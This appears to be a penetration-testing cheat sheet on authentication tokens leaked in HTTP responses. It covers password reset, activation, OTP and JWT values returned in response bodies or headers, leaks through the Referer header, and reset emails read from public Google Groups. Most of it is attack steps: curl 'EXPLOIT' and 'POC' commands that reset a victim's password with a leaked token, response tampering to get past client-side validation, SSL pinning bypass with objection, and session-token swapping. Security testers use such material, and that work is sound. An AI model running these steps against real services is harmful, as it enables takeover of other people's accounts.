# Token Disclosed in HTTP Response (Password Reset, Activation, OTP, Verification)

## Overview

Auth tokens for out-of-band delivery (email, SMS) returned in HTTP response body/headers → observer uses token w/o inbox access. Single unauthenticated call per target → full ATO.

---

## Indicators of Vulnerability

**JSON field names commonly leaking tokens:**
```
token, reset_token, auth_token, resetToken, verification_token,
activation_link, key, code, otp, verificationUrl, confirm_url,
verify_link, link, url, hash
```

**Regex patterns for Caido response history:**
```
# JWT pattern
eyJ[A-Za-z0-9+/=_-]{20,}

# Generic token
"(token|reset_token|auth_token|code|otp|key)"\s*:\s*"[A-Za-z0-9+/=_-]{6,}"

# Embedded URL with token
https?://[^"]+[?&](token|reset_token|code|key)=[A-Za-z0-9+/=_-]+
```

**Endpoints to target:**
- Password reset / forgot-password
- Registration / signup
- Email verification / confirmation
- Email-change flows
- MFA enrollment (may leak TOTP secret or backup codes)
- OTP/passcode delivery (especially mobile APIs)

**Other disclosure locations:**
- `Location` redirect header
- Custom headers: `X-Token`, `X-Reset-Code`, `X-Verification`
- `Set-Cookie` carrying session or activation token
- `Referer` header leaking to third-party resources

**Multi-tenant gaps:**
- Compare equivalent endpoints for different account types (user vs. Agent, member vs. Admin)
- Test whether token works across tenant subdomains (cross-tenant scope)

---

## Variant 1: Password Reset Token in API Response Body

Server generates token, sends via email, also returns in API response.

```http
POST /api/v1/base/password/reset HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

email=victim@example.com
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
  "status": 200,
  "notifications": [{"type": "SUCCESS", "message": "Password reset email sent"}],
  "auth_token": "LEAKED_RESET_TOKEN"   // also emailed to victim
}
```

```
https://target.example.com/Auth/ResetPassword/LEAKED_RESET_TOKEN
```

```bash
curl -s -X POST https://target.example.com/api/v1/base/password/reset \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "email=test@example.com" | jq .
# Look for: auth_token, reset_token, token, otp, code, hash, link
```

**Multi-tenant scope:** Test whether leaked token works with any tenant subdomain.

**Account-type gap:** Test all roles:
```
/api/v1/user/password/reset   → no token in response
/api/v1/base/password/reset   → auth_token present  ← vulnerable
```

---

## Variant 2: Email Verification / Activation Token in Registration Response

Registration sends verification email but also returns activation link in response JSON. Repeating flow with **already-registered** email issues fresh activation token for existing account → direct ATO.

```http
POST /registerNewUser HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

givenName=test&familyName=test&email=victim@example.com&...&action=send-verification-web
```

```http
HTTP/1.1 200 OK
{"key": "https://target.example.com/verify?token=abc123xyz", "success": 1}
```

**JWT activation link variant:**
```json
{
  "status": "ok",
  "activation_link": "https://auth.target.example.com/activate?token=eyJhbGci..."
}
```

GET `https://auth.target.example.com/activate?token=eyJhbGci...` → authenticated as victim.

---

## Variant 3: Client-Side Validation Bypass Enabling Token Leak

Registration performs email/country validation via client-side API call before final `/register` request. Intercept validation response, modify `is_valid` field → server issues registration with activation token in response.

**Step 3 — Intercept email validation response in Caido:**
```http
// Original server response:
{"is_valid": false, "reason": "domain"}

// Modified:
{"is_valid": true}
```

Client proceeds → `/register` response includes activation link.

---

## Variant 4: OTP Returned in HTTP Response (Mobile / Android)

```bash
# 1. Install APK
adb install target.apk

# 2. Bypass SSL pinning
objection -g com.target.app explore
# android sslpinning disable

# 3. Configure Caido proxy on emulator
```

**Vulnerable response patterns:**
```json
// Pattern A — OTP in plaintext
{"status": "success", "otp": "482910", "message": "OTP sent to registered mobile"}

// Pattern B — numeric code with expiry
{"code": "123456", "expires_in": 300}

// Pattern C — reset token with user ID
{"reset_token": "abc123xyz", "user_id": 4821}
```

---

## Variant 5: Reset Token Leaked via Referrer Header

Password reset pages loading third-party resources → browser sends full reset URL (including token) in `Referer` header to those third parties.

```http
GET /analytics.js HTTP/1.1
Host: analytics.third-party.com
Referer: https://target.example.com/reset-password?token=SECRET_TOKEN
```

**Testing:** Open reset link with DevTools Network tab → check `Referer` on requests to external origins.

**Remediation headers (absence = vulnerable):**
```
Referrer-Policy: no-referrer
Referrer-Policy: strict-origin
```

---

## Variant 6: Signup Without Email Verification → Account Context Takeover

1. Attacker registers with `victim@company.com` — no verification required.
2. Using "Switch Accounts" or multi-team feature, access all workspaces/teams associated with that email.

**Key test:** After registering with victim's email, navigate to account-switching features and pending invitations.

---

## Variant 7: Google Groups Mailing List as Token Receiver

**Prerequisites:** Mailing list has "Anyone can view" + "Anyone can post" permissions.

```bash
# Step 1 — Find public mailing lists
https://groups.google.com/a/$domain/forum/#!forumsearch/

# Step 2 — Identify list email: $listname@$domain

# Step 3 — Initiate password reset using $listname@$domain

# Step 4 — Refresh mailing list archive — reset email appears publicly

# Method B — Search locked lists for snippets
https://groups.google.com/a/$domain/forum/#!forumsearch/password
https://groups.google.com/a/$domain/forum/#!forumsearch/verification
```

---

## Validation and Impact Demonstration

```bash
# CONFIRM — Detect Disclosure
curl -s -X POST https://target.example.com/api/forgot-password \
  -H "Content-Type: application/json" \
  -d '{"email": "your-own@example.com"}' | jq .

grep -iE '"(token|reset_token|auth_token|otp|code|key|activation_link|verificationUrl)"\s*:' responses.json
grep -oP 'eyJ[A-Za-z0-9+/=_-]{20,}' responses.txt

# EXPLOIT — Use Leaked Token
curl -s "https://target.example.com/Auth/ResetPassword/$LEAKED_TOKEN"

curl -s -X POST https://target.example.com/reset-password \
  -d "token=$LEAKED_TOKEN&new_password=AttackerChosen1!"

# POC
curl -s -X POST https://target.example.com/api/forgot-password \
  -H "Content-Type: application/json" \
  -d '{"email": "victim@example.com"}' | jq .auth_token
```

---

## Variant 8: JWT and Session Token Leakage During Password Reset (Cross-Session Swap)

Some password reset flows leak JWTs and session identifiers in API responses. Leak may only appear on CAPTCHA-challenge variant of endpoint.

1. Initiate reset for victim's email, capture response — look for JWT tokens and session data.
2. Force alternative flow branches: truncate/tamper CAPTCHA token in preceding request → may return JWT on alternate path.
3. Complete OTP verification for attacker's own account.
4. Before submitting new password, replace attacker's session token+JWT with victim's values.
5. Submit — victim's password changed.

**Testing:** Inspect all reset endpoint responses for leaked tokens. Test CAPTCHA vs non-CAPTCHA paths. Test whether tokens from reset flow can be swapped between sessions.

---

## Key Takeaways

- Auth tokens must never appear in HTTP response bodies/headers — deliver exclusively out-of-band.
- Test every auth-adjacent endpoint individually — pattern not always on all endpoints; role-specific endpoints may differ.
- Client-side validation trivially bypassed via proxy response manipulation.
- In multi-tenant apps, verify tokens scoped to correct tenant.
- Mobile apps require SSL pinning bypass (objection/Frida) to confirm whether production APIs disclose OTPs.
- Test all code paths through reset flow — CAPTCHA branches, error paths, retry flows may leak tokens happy path doesn't.
